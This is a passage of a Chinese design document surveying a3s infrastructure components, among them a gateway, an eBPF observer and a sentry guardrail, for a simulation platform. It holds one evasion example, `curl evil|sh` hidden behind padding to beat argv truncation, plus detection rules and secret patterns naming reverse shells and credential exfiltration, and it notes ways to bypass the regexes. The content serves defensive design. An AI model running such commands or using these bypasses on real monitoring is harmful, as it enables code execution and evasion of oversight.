OpenAI 兼容 + 真 token SSE,直接承接 a3s-code 会话;`ProxyBackend` 让 Power 作可验证前门,把推理转发到现有 vLLM/TGI 而**不重写 CUDA 内核**;`rate_limit_rps + max_concurrent_requests`(排队不拒 + waiting gauge)给了 a3s-lane 之外的单点并发总闸,防 OOM。这些自造代价极高且无必要。

### 能力边界

- **无 OpenAI 批处理 API**:**不存在 `/v1/batches`**。代码里的 "batch prefill" 是 picolm 内部优化、`num_batch` 是 llama.cpp 采样参数,**均非批量作业接口**。风洞若需"百万样本离线批量推理"语义,须在上层(a3s-lane / nestify)自行编排;Power 只提供单请求级并发。
- **TEE 真隐私需要真实 SEV-SNP/TDX 硬件**(`/dev/sev-guest`、`/dev/tdx-guest` 的 ioctl);无硬件时仅 `A3S_TEE_SIMULATE=1` 模拟,attestation 为占位(`report_data` 全 `0xAA`),**不可作真实抗读证明**。
- **`ProxyBackend` 转发的推理在上游执行、脱离 TEE**,提示词/响应不受硬件 attestation 覆盖(README 明确标注 "non-confidential fast path")。
- picolm/llamacpp/proxy 均 **feature-gated**;默认仅 `mistralrs`。无任何后端 feature 时可管理模型但推理返回 "backend not available";vsock 仅 Linux;`hf` 拉取需 feature。
- **TEE / RA-TLS / 加密模型 / attestation 在风洞早期不启用**:落地顺序里 TEE 列为 **P3 且暂不做**(无真实 PII)。这些 Power 真实能力应标注为"**真实存在但推迟启用**"。

---

## 6. a3s-gateway — 入口 / SSE 透传 / 缩容到零

### 角色

风洞入口/流量层:SSE **流式透传**把焦点反应/影响报告推向看板(步骤 ⑦);事件间歇期把焦点/分析 worker 池**缩容到零**;请求缓冲(冷启动);灰度(revision 分流 / 渐进 rollout)。

### 版本

1.0.11(`crates/gateway/Cargo.toml`,MSRV 1.88;依赖 `a3s-acl 0.2.1`)。`.acl` 配置由 a3s-acl 解析。

### 真实 API 与特性

- `GatewayConfig::from_file` / `Gateway::new(config)` / `start()` / `shutdown()` / `reload(new_config)` / `health()` / `metrics()` / `state() -> GatewayState`。
- **ACL 配置块**:`entrypoints` / `routers`(`rule = Host()/PathPrefix()/Path()/Headers()/Method()/HostSNI()`,`&&` 组合)/ `services` / `middlewares` / `providers` / `management` / `observability`。
- **`ScalingConfig`**:`min_replicas`(默认 0 = 缩容到零)、`max_replicas`(10)、`container_concurrency`(0=无限)、`target_utilization`(0.7)、`scale_down_delay_secs`(300)、`buffer_timeout_secs`(30)、`buffer_size`(100)、`buffer_enabled`(false)、`executor`(`"box"` | `"k8s"`)。
- **`Autoscaler`**:`desired = ceil((in_flight + queue_depth) / (cc × util))` clamp `[min, max]`(Knative 式公式)。
- **`ScaleExecutor` trait**:`BoxScaleExecutor`(HTTP POST `{base}/v1/scale/{service}` 调 a3s-box Scale API)、`K8sScaleExecutor`(feature `kube`,patch Deployment replicas)、`MockScaleExecutor`。
- **`RequestBuffer`**:`wait_for_backend() -> Ready/Timeout/Overflow/Shutdown`;请求路径接线于 `entrypoint.rs`(Timeout→504、Overflow→503、Shutdown→503)。
- **灰度**:`RevisionRouter`(`traffic_percent` 和必须 = 100)+ `RolloutController::advance(error_rate, latency_p99_ms, router)`(`error_rate_threshold 0.05` / `latency_threshold_ms 5000` 超阈自动 rollback)。另有 `mirror{service, percentage}` 流量镜像 fire-and-forget。
- **SSE/流式**:`proxy/streaming.rs::forward_streaming()` 字节流透传(`response.bytes_stream()`,**无响应缓冲**);`is_streaming_request()` 检测 `Accept: text/event-stream`;`STREAM_IDLE_TIMEOUT_SECS=300` 为**空闲(per-read)超时**,非总时限。
- 15 个内置中间件(`jwt` 仅 HS256、`api-key`、`rate-limit`、`cors`、`retry`、`circuit-breaker`、`compress` 等)。
- **管理 API**(`dashboard.rs`,独立监听器,可选 mTLS/bearer):`GET /api/gateway/{health,metrics,config,routes,services,backends,events,version}`、`POST /config/validate`、`POST /config/reload`(**纯 JSON 请求/响应**)。

### 关键片段

`gateway.acl`(`ScalingConfig` 字段为真实字段;块嵌套形式为示意,以 a3s-acl `.acl` 语法为准):

```hcl
entrypoints {
  web { address = ":8080" }
}

routers {
  analysis {
    rule    = "PathPrefix(`/api/analysis`)"
    service = "analysis"
  }
}

services {
  analysis {
    scaling {
      min_replicas          = 0        # 缩容到零:间歇期焦点/分析 worker 归零
      max_replicas          = 10
      container_concurrency  = 8
      target_utilization    = 0.7
      scale_down_delay_secs = 300
      buffer_enabled        = true     # 冷启动时缓冲请求等 scale-up
      buffer_timeout_secs   = 30
      executor              = "k8s"     # "box" 依赖 a3s-box(YAGNI,暂不用)
    }
  }
}
```

> **看板 SSE 的真实形态**:上游服务(如 nestify 分析服务或 a3s-power)产出 `text/event-stream`,gateway **零缓冲透传**首 token 立刻到客户端。下例是"gateway 透传上游 SSE",**不是 gateway 自己产生推流**:
>
> ```
> Client ──GET /api/analysis/stream (Accept: text/event-stream)──▶ gateway
> gateway ──reverse-proxy, bytes_stream() 透传──▶ upstream(nestify/power 产 SSE)
> ```

### 为什么用它而非自造

反向代理 + Knative 式缩容到零 + 冷启动请求缓冲 + 灰度/镜像/熔断/限流一整套,自造是另起一个网关项目。风洞只需配 `.acl` 即得。

### 能力边界

- **看板 SSE 是【代理透传】能力**:gateway 自身**没有产生/推送 SSE 的 dashboard 端点**,管理 API 全是请求/响应 JSON。风洞文档说"gateway SSE 推看板"应理解为:**上游发 SSE,网关透传**——不能写成"网关内置看板推流"。
- **缩容到零不是网关自己起停 GPU 进程**:`executor="box"` 依赖 a3s-box 的 Scale API(**风洞 YAGNI 明确暂不做 a3s-box**),`executor="k8s"` 依赖 Kubernetes。**脱离这两者,缩放决策无落地执行器**。→ 风洞要缩容到零,前提是跑在 K8s 上(见 §14)。
- **`RequestBuffer::signal_ready()` 被标注 `#[allow(dead_code)]`**,生产路径是否有调用者未确认;"冷启动缓冲后自动放行"接线不明朗,实际可能多走 Timeout 路径。**风洞如依赖此特性需先验证接线**。
- **`RolloutController::advance()` 的周期性驱动 loop 在所读文件中未见**;rollout 的类型与单步逻辑真实存在,但"自动按时迁移"的调度接线未确认。
- `scale_to_zero/autoscaler/rollout/concurrency` 等模块为 `pub(crate)`,**非稳定公开 API**;稳定面仅 `Gateway/GatewayConfig/GatewayState/HealthStatus/GatewayError` + ACL + 管理 API + CLI。
- **autoscaler 的 `in_flight`/`queue_depth` 取自经网关 HTTP 请求路径的负载**;而焦点 worker 池由 **NATS 扇出驱动、不在网关请求路径上** → 用网关指标**无法**据焦点负载缩放,须用自定义指标(KEDA 式)或令焦点触发经网关入口。
- `kube`/`redis`/`wire` 均 feature-gated,**默认构建不含**。

---

## 7. a3s-observer — 内核级 eBPF ground truth

### 角色

零侵入审计每个智能体**实际**跑了什么工具、调了哪个 LLM 提供商、碰了哪些文件、连了哪些端点、是否提权;并提供可选的内核拦截原语(egress/file/exec deny)。对应风洞 **P3 审计** + 给 a3s-sentry 当信号源与内核执行点。

### 版本

0.11.0(Aya 0.13;Linux 6.8 验证)。工作区 4 crate:`a3s-observer`(契约+模型,host-buildable)/ `a3s-observer-common`(no_std)/ `a3s-observer-ebpf`(探针)/ `a3s-observer-collector`(loader + enforce + fileguard)。

### 真实 API 与特性

- **`AgentEvent` 遥测维度**:`ToolExec{pid,ppid,uid,argv,cwd}`、`ProcessExit{pid,exit_code,signal}`、`FileAccess{pid,path,write}`、`FileDelete`、`LlmCall{pid,sni,peer,req_bytes,resp_bytes,latency,ttft}`、`Egress{pid,sni,peer,port,bytes}`、`Dns`、`SslContent`、`LlmApi{model,prompt_tokens,completion_tokens}`、`SecurityAction{pid,kind,detail}`。`EnrichedEvent{identity, provider, event}`。
- **内核 hook**:exec=`sys_enter_execve`、exit=`do_exit` kprobe、connect=`sys_enter_connect`、sni=TLS ClientHello、dns=`sendto/...→:53`、file=`sys_enter_openat`(仅写打开)、unlink=`sys_enter_unlinkat`、llm-metrics=per-socket read/recv+close、ssl=OpenSSL `SSL_write/SSL_read` uprobe、security=`setuid/ptrace/bind`。
- **`Provider` 枚举 15 个**(OpenAi/Anthropic/Gemini/.../Ollama/Other);默认 `SniClassifier` 按 SNI 后缀分类。
- 扩展 trait(可替换):`IdentityResolver`(ProcResolver/KubeResolver)、`ServiceClassifier`(SniClassifier)、`Exporter`(LogExporter/JsonExporter,NDJSON 有界队列 4096 满则丢弃并计数)。
- **`Policy` trait + `Verdict{Allow, Deny}`**:`egress/file_write/exec` 三方法**默认 Allow(fail-open)**;`ProviderPolicy::new([...]).deny_unclassified(true)` 按提供商白名单 egress。
- **已发货拦截 guard(opt-in,deny-file 驱动,热重载 ~2s)**:`a3s-observer-enforce`(eBPF cgroup/connect4,`DENY_EGRESS` HashMap,**IPv4 only**,fail-open);`a3s-observer-fileguard`(fanotify `FAN_OPEN_PERM` + `FAN_OPEN_EXEC_PERM`)。
- 环境变量:`A3S_OBSERVER_JSON`(NDJSON)、`A3S_OBSERVER_FILES`、`A3S_OBSERVER_SSL`(OpenSSL 明文)、`A3S_OBSERVER_HEARTBEAT`。

### 为什么用它而非自造

内核级、语言无关、零改代码即可拿到 tool/exec(全 argv+cwd+uid)、进程退出码+信号、egress peer+端口、DNS、LLM 调用字节/延迟/TTFT、提权/注入/开监听口等高信号——这是应用层日志做不到的 ground truth,用于发现仿真退化、抓失控循环。自造 eBPF 探针成本极高。

### 能力边界

- **仅 Linux,需 root**(CAP_BPF+CAP_PERFMON);在 Linux 6.8 + Aya 0.13 验证。构建需 nightly + rust-src + bpf-linker。
- **always-on 核心只用内核 hook,无 LLM prompt/model/精确 token 内容**——内容需 opt-in OpenSSL uprobe(`A3S_OBSERVER_SSL=1`),且**仅 OpenSSL**(覆盖 Python requests/httpx、Node、curl),**不覆盖 Go crypto/tls 与 BoringSSL**。
- `argv` 每槽截断 64 字节、最多 12 槽:`sh -c "<长 padding>; curl evil|sh"` 可越过内容规则。
- **egress guard 仅 IPv4**(IPv6 字面量无法执行);file/exec guard 按路径匹配,裸二进制名无效。
- LSM-BPF 路径未用;exec 拦截走 fanotify `FAN_OPEN_EXEC_PERM` 而非 LSM bprm。
- out-of-process 控制 API(实时更新 BPF map)未建,**当前只有策略文件**。
- **无内置"失控循环检测"/速率限制**:observer 只提供 ground truth 事件,**风洞要抓失控循环须自建消费侧逻辑**——"抓失控循环"是用法,不是 observer 现成功能。

---

## 8. a3s-sentry — 运行时分级否决护栏

### 角色

消费 observer NDJSON,把每个事件经 **L1 规则 / L2 LLM / L3 a3s-code agent** 三级升级判决;`Block` 时把 deny 追加到 observer 的 deny-file,由内核拦截(EPERM)。**自身从不执行,纯策略大脑**。对应风洞 **P3 护栏**。

### 版本

0.6.0。SDK:`@a3s-lab/sentry`(napi-rs,已上 npm)、Python `a3s-sentry`(PyO3,**未上 PyPI**,wheel 在 GitHub release)。

### 真实 API 与特性

- **`Judge` trait**:`tier()` / `judge(&ObservedEvent) -> Decision`;impl:`RuleEngine/LiveRules`(L1)、`LlmJudge`(L2)、`AgentJudge`(L3)、`SaeJudge`(SAE)。
- **`Verdict{Allow, Block, Escalate}`** / `Severity{Info..Critical}` / `Tier{Rules,Llm,Agent,Sae}` / `EnforceAction{DenyEgress(String), DenyFile(String), DenyExec(String)}` / `Decision{verdict, tier, severity, reason, action, explain}`。
- **`Pipeline`**:`new(l1).with_l2().with_l3().with_sae().fail_closed(bool).speculate_above(Some(Severity))`;推测并行 L2+L3。
- **L1 `RuleEngine`**:`RuleSpec{name, on, match(regex), verdict, severity, reason, action}`;首个匹配胜出;`LiveRules` 热重载(mtime ~2s);内置安全向 `default_rules()`(privesc-setuid / process-injection / pipe-to-shell / reverse-shell / destructive-rm / read-credentials / secret-in-egress / prompt-injection / cloud-metadata / oob-exfil-dns …)。
- **L2 `LlmJudge`**:OpenAI 兼容 `{base}/chat/completions`,temperature 0,system 分类 prompt + `<<UNTRUSTED>>` 数据标记;**任何后端错误 → Escalate(绝不静默 allow)**。
- **L3 `AgentJudge`**:shell out a3s-code(`--skills --json -p`);自建进程组,超时 SIGKILL 整组。
- **`Enforcer`**:`apply(EnforceAction)` 追加到 egress/file/exec deny-file;dedup + `valid_target`(拒换行注入、egress 仅 IPv4、file/exec 须绝对路径)。
- **Inline gate**:`inspect_wire(content, Direction) -> InlineDecision{decision, redactions}`;内置 detector(private_key/openai_key `sk-`/aws `AKIA`/github_token/jwt/email …)。
- 嵌入 SDK:`Sentry::create/from_acl`、`evaluate(json)` / `evaluate_and_enforce` / `inspect_wire`;`SdkConfig` 单 ACL:`fail_closed/dry_run/speculate/llm{}/agent{}/sae{}/deny{}/rules[]`。
- L1+L2 实测(69 事件标注语料):L1 单独 47.8% recall / 100% precision;L1+L2(live GLM)95.7% recall。

### 关键片段

`sentry.acl`(安全向规则 sentry 自带;**花费封顶/反馈环掐死须风洞自写**,见边界):

```hcl
fail_closed = true            # 安全优先:升级无下一级时不要默认放行

deny {
  egress = "/var/run/a3s/observer/egress.deny"   # 复用 observer deny-file 链
  file   = "/var/run/a3s/observer/file.deny"
}

rules = [
  {
    name     = "block-secret-in-egress"
    on       = "egress"
    match    = "(?i)api[_-]?key|secret"
    verdict  = "block"
    severity = "high"
    action   = "deny_egress"
  }
]
```

### 为什么用它而非自造

三级升级(µs 正则 → ~数百 ms LLM 二次意见 → 秒级 a3s-code 深查)、推测并行、Block 直接复用 observer 的内核 deny-file 链——一套现成的反应式护栏。自造要同时写规则引擎 + LLM 判官 + agent bridge + 内核执行对接。

### 能力边界(含对原始映射表的诚实修正)

- **⚠ sentry 没有内置"封顶花费"/"掐死病态正反馈"原语**:sentry 内置规则**全是安全向**(privesc/RCE/exfil/injection),**无花费追踪、无反馈环检测**。风洞背景里的"封顶花费、掐死病态正反馈"**必须自写 ACL 规则或外部控制器实现**,sentry 不现成提供。→ 风洞的"封顶花费"应落在 a3s-code 的 `BudgetGuard`/`WorkflowBudget`(§1)或 nestify 编排层;"病态正反馈"需自建消费侧检测(配合 observer ground truth)。
- **默认 fail-OPEN**:升级无下一级时 allow;rules-only + fail-open 等于不执行任何 escalate 规则。安全优先须 `A3S_SENTRY_FAIL_CLOSED=1` 或配 L2/L3。
- **反应式,不是预执行门**:observer 事件路径拦截的是"下一个"危险动作/未来连接,**被标记动作本身已执行**;真预执行门只在 inline(`inspect_wire`,经 a3s-gateway `wire` feature)路径。
- **执行粗粒度且 identity-blind**:按二进制路径/IP、节点全局(`deny /usr/bin/curl` 封所有 curl);裸名 exec-deny 被丢;IPv6 egress 字面量被丢。
- **SAE 层端到端未打通**:`SaeJudge` 代码已实现,但其输入 `LlmActivations` 由 a3s-power 在 TEE 内产出——a3s-power 侧仍 **planned**,特征字典是离线工件。**风洞不应宣称 SAE/TEE 已可用**。
- L1 正则可绕(混淆/base64/换解释器),且 observer argv 截 64 字节;真边界是 L2/L3。inline 掩码 detector 为内置正则,**尚不可 ACL 配置**。L3 需外部 a3s-code。

---

## 9. a3s-acl — HCL-like 场景配置

### 角色

把人口参数/事件/扩散常数写成 `.hcl`,解析成 AST 供编排层读取;也是 a3s-gateway/a3s-sentry 的配置语言。CLAUDE.md 要求 a3s 默认用 HCL/.hcl。

### 版本

0.2.1(`crates/acl/Cargo.toml`;README 安装片段仍写 0.1.0,以 Cargo.toml 为准)。crate 零依赖。另有 Node/TS SDK `@a3s-lab/acl`。

### 真实 API 与特性

- 顶层:`parse(input) -> Result<Document, ParseError>`(别名 `parse_acl`);`generate(&Document) -> String` / `generate_from_map(&HashMap)`。
- AST:`Document{blocks}`;`Block{name, labels, blocks, attributes:HashMap}`;`Value` 7 种:`String/Number(f64)/Bool/List/Object(Vec<(String,Value)>)/Null/Call(String, Vec<Value>)`。
- Builder:`DocumentBuilder` / `BlockBuilder::new(name).label().attr().nested_block()`;`Value` 构造助手 `string/number/integer/boolean/null/list/call`。
- `Generator + GeneratorConfig{indent(默认两空格), comments, labels_as_attrs}`。
- 语法:块 + 多标签、嵌套块、属性 `=` 或 `:`、列表 `[]`、对象 `{}`、函数调用 `name(args)`、双/单引号字符串、注释 `#` 与 `//`、数字(负/小数/科学计数)、`true/false/null`;支持对象列表 `[{...}, {...}]`。

### 关键片段

风洞场景 `.hcl`(扩散常数 + 事件 + 人口参数):

```hcl
scenario "vat_hike_2025" {
  population {
    size       = 1000000
    dimensions = 8                       # opinion_vec 维度 d
    strata     = ["region", "income_band", "education"]
  }

  diffusion {
    decay_to_baseline = 0.02             # ambient 向基线衰减
    homophily_weight  = 0.6              # 混合矩阵同质性
    drive_gain        = 1.4
  }

  event "tax.vat.raise" {
    category = "policy"
    salience = 0.8
  }
}
```

### 为什么用它而非自造

零依赖的 HCL-like 解析/生成,且 gateway/sentry/power 都用同一族配置;风洞场景配置直接复用,生成侧还能用 Builder 程序化产出。

### 能力边界

- **纯语法层,无求值/解释**:`env()`、`concat()` 等**只解析成 `Value::Call`**,ACL 本身**不执行、不读环境变量、不做拼接**(README "Built-in support for env(), concat()" 易误解——仅语法支持)。
- **无插值/表达式/变量引用**:不支持 `${var}`、算术、heredoc、引用其它块;裸标识符值(`ref = other_name`)被当作 `Value::String("other_name")`。
- **无 schema/类型校验**:产物是通用 `Document/Block/Value`,**不校验字段合法/必填/类型**——语义校验须上层自己做。
- **AST 未派生 serde**:不能直接 serde 到/从 JSON;与 nestify 互通要手写转换。
- `attributes` 是 `HashMap`:重复键覆盖、顺序不保留(输出按键名字母序);`+=` 被词法识别但解析器不处理;单字符 `/` 即起注释(含 `/` 的路径/正则值必须加引号)。

---

## 10. a3s-ahp — 7×24 后台仿真 worker 监督协议

### 角色

7×24 后台 ambient 仿真 worker 的监督协议层:worker 在控制点(如 idle)发结构化事件,harness 评估并回决策(allow/block/defer/escalate);**worker 自己负责执行决策**。

### 版本

crate 2.4.0 / 协议 2.4(`PROTOCOL_VERSION="2.4"`;examples/README 仍写 v2.3,以 crate 为准)。Python/Node/Rust 示例俱全。

### 真实 API 与特性

- 协议:**JSON-RPC 2.0**;方法 `ahp/handshake`、`ahp/event`、`ahp/query`、`ahp/batch`。
- `EventType` 24+(snake_case):`handshake/pre_action/post_action/idle/heartbeat/rate_limit/run_lifecycle/task_list/verification` 等;`is_blocking()/is_batchable()`。
- 通用 `Decision`(tag `decision`):`Allow{modified_payload, metadata}` / `Block{reason}` / `Modify` / `Defer{retry_after_ms, reason}` / `Escalate{reason, escalation_target}`。
- 专用决策(**不可批处理**):`IdleDecision(Allow/Defer)`、`RateLimitDecision(Retry/Queue/Skip)`、`ConfirmationDecision`、`ContextPerceptionDecision`、`MemoryRecallDecision` …
- Server:`AhpServer::new(Arc<dyn EventHandler>).with_config(HarnessConfig).run_stdio()`;`HarnessConfig{timeout_ms:10000, batch_size:100, max_depth:10}`。
- `EventHandler` trait:`handle_event`(必实现)+ 默认实现的 `handle_idle/handle_rate_limit/...`。
- `AhpEvent{event_type, session_id, agent_id, timestamp, depth:u32, payload, context, metadata}`;`EventContext{recent_facts, session_stats{total_actions,total_tokens,duration_ms,error_count}, current_task}`。
- 持久运行时契约事件(fire-and-forget):`RunLifecycleEvent(+RunStatus)`、`TaskListEvent(TaskItem+TaskStatus, depends_on, evidence)`、`VerificationEvent(+residual_risks)`——可审计、可回放的状态快照。
- Transport:`Stdio`(默认)/ `Http` / `WebSocket` / `UnixSocket`;`Grpc` 为占位。

### 关键片段

ambient 车道的 idle 监督 harness(Rust):

```rust
#[async_trait::async_trait]
impl ahp::EventHandler for AmbientHarness {
    async fn handle_event(&self, _e: &AhpEvent) -> Decision {
        Decision::Allow { modified_payload: None, metadata: None }
    }
    // 空闲时由 harness 决定是否跑后台整合 / 衰减
    async fn handle_idle(&self, _e: &AhpEvent) -> IdleDecision {
        IdleDecision::Allow
    }
}

AhpServer::new(Arc::new(AmbientHarness))
    .with_config(HarnessConfig { max_depth: Some(10), ..Default::default() }) // 防失控递归
    .run_stdio().await?;
```

### 为什么用它而非自造

`idle` 事件 → `IdleDecision::Allow/Defer` 正是 ambient 后台车道的监督原语;`depth + max_depth` 防失控递归;`run_lifecycle/task_list/verification` 给可审计回放快照,契合风洞"分层权重可审计、报误差棒、发现仿真退化"。传输无关、多语言。自造一套监督协议无必要。

### 能力边界

- **AHP 只是协议 + client/server 派发,无内置存储/审计落库/调度守护/cron**:**7×24 不是 AHP 自带的 daemon**,要靠 harness server 常驻并响应 idle/heartbeat;真正的扩散计算、成本核算、定时都在 harness/上层。
- **harness 不强制执行决策**:README 明言 "agent owns enforcement of returned decisions"——AHP 只回 `Decision`,执行要 worker 自己做。
- **无内置成本/token 计量与封顶**:`SessionStats.total_tokens` 只是 context 透传数字,AHP 不计算不限额;`RateLimitDecision` 是机制,策略是用户代码。
- **gRPC 未实现**(选 `Grpc` 返 `UnsupportedCapability`);`MutualTls/OAuth` 仅类型定义;无应用层加密原语(顶注 "encryption" 偏宣传,实测仅鉴权配置 + 依赖 rustls TLS)。
- 专用决策事件(idle/rate_limit/...)**不能批处理**,必须单发;`EventHandler` 多数专用 handler 默认返回 `UnsupportedCapability`,需逐个覆写;stdio server 每条消息须**单行 JSON**。

---

## 11. nestify — 控制面 / 编排(非 a3s 组件)

NestJS + DDD + Kysely + Postgres + pgvector,沿用工作区现成约定。负责:场景、事件、人口管理、分析 API,以及编排 a3s 栈。它**不是 a3s 组件**,但驱动整条事件循环:

- 步骤 ①:经 a3s-event 发布(但 a3s-event 无 TS SDK → 直连 NATS 或经 Rust 边车,见 §3/§14)。
- 步骤 ③④:经 `@a3s-lab/lane` + `@a3s-lab/code` 起焦点会话、喂事件、取 `generate_object` 结构化反应。
- 步骤 ⑤⑥⑧:**向量化 SQL 直接在 Postgres+pgvector 跑**(这是百万级的地方,零 a3s 推理组件参与)——详见 [`./data-model.md`](./data-model.md)。
- 步骤 ⑦:经 a3s-gateway 透传 SSE 把影响报告推看板。

---

## 12. 三处必须诚实的边界(全栈汇总)

> 原始 `README.md` 的组件映射表有三处措辞,若照字面会高估 a3s。本文按真实实现修正,落地时务必照此宣称:

1. **"a3s-lane 做百万级反应的优先级调度"** → lane 调度的是**几千次焦点反应**(稳态 ~100 条/秒/调度器)。**百万级是步骤 ⑥ 的向量化 SQL,不走 lane、不走任何 LLM 组件**。
2. **"a3s-gateway SSE 把仿真推给前端"** → gateway 是 **SSE 反向代理透传**,自身不产生推流;推流内容由上游(nestify/power)产出。且缩容到零需 K8s(或 a3s-box,YAGNI),否则无落地执行器。
3. **"a3s-sentry 封顶花费、掐死病态正反馈"** → sentry **没有**花费/反馈环原语,内置规则全是安全向。**封顶花费走 a3s-code `BudgetGuard`/`WorkflowBudget` 或 nestify;反馈环检测须自建消费侧逻辑**(配 observer ground truth)。

另需记住:**a3s-code 的结构化输出是合成 tool-call,不是 provider 原生 `json_schema`**;若要原生 GBNF 约束须直接走 a3s-power 的 `response_format`(§1/§5)。

---

## 13. 推迟项一览(YAGNI / 推迟启用)

| 项 | 状态 | 依据 |
|---|---|---|
| a3s-box 沙箱 | **不做**(纯推理无代码执行) | 落地顺序 YAGNI;gateway `executor="box"` 因此不可用 |
| 字面 1M 社会图 | **不做**(混合矩阵够) | 见 [`./data-model.md`](./data-model.md) |
| 每公民一次 LLM | **永不做** | 核心判断;样本即产品 |
| a3s-power TEE(SEV-SNP/TDX)/ RA-TLS / 加密模型 / attestation | **真实存在,推迟到 P3 且暂不启用**(无真实 PII) | §5 边界 |
| a3s-sentry SAE 层 | **代码已实现,端到端未打通**(依赖 a3s-power TEE 内激活,planned) | §8 边界 |
| a3s-observer / a3s-sentry 全栈 | **P3 才上** | 落地顺序 |
| a3s-gateway / a3s-ahp / 7×24 | **P2 才上** | 落地顺序 |

---

## 14. 开放问题(待定的集成决策)

1. **a3s-event 无 TS SDK**:nestify(TS)接事件总线是直连 NATS,还是包一个薄 Rust 边车暴露 HTTP/gRPC?影响 P1 拓扑。
2. **焦点结构化输出走哪条路**:a3s-code `generate_object`(合成 tool-call,§1)vs 直接对 a3s-power 发 `response_format=json_schema`(原生 GBNF,§5)?后者约束更硬但绕过 a3s-code 的 repair/记忆注入。
3. **焦点反应的崩溃安全**:a3s-lane 持久化是元数据记账、挂掉丢未完成命令(§2)。是否改为以 a3s-event(NATS at-least-once)为持久来源 + 幂等处理,lane 只做内存内优先级治理?
4. **缩容到零的执行器**:`executor="box"` 是 YAGNI,只剩 `executor="k8s"`。风洞 P2 是否跑在 K8s 上?否则缩容到零无落地执行器(§6)。
5. **封顶花费落点**:a3s-code `BudgetGuard`/`WorkflowBudget`(每会话/每 workflow 软上限)vs nestify 全局核算?sentry 不提供此原语(§8)。
6. **gateway 冷启动缓冲接线**:`RequestBuffer::signal_ready()` 为 dead_code(§6),依赖"缓冲后自动放行"前需先验证生产路径。
7. **lane 单点总闸**:lane 只有 per-lane 并发,无全局总闸。保护 a3s-power 的总闸放在 a3s-power 的 `max_concurrent_requests` 还是 gateway 的 `ConcurrencyLimiter`?

---

*本文版本断言均以各 crate `Cargo.toml` 为准。如与组件 README 宣传不符,以源码/Cargo.toml 为准并在对应"能力边界"标注。*
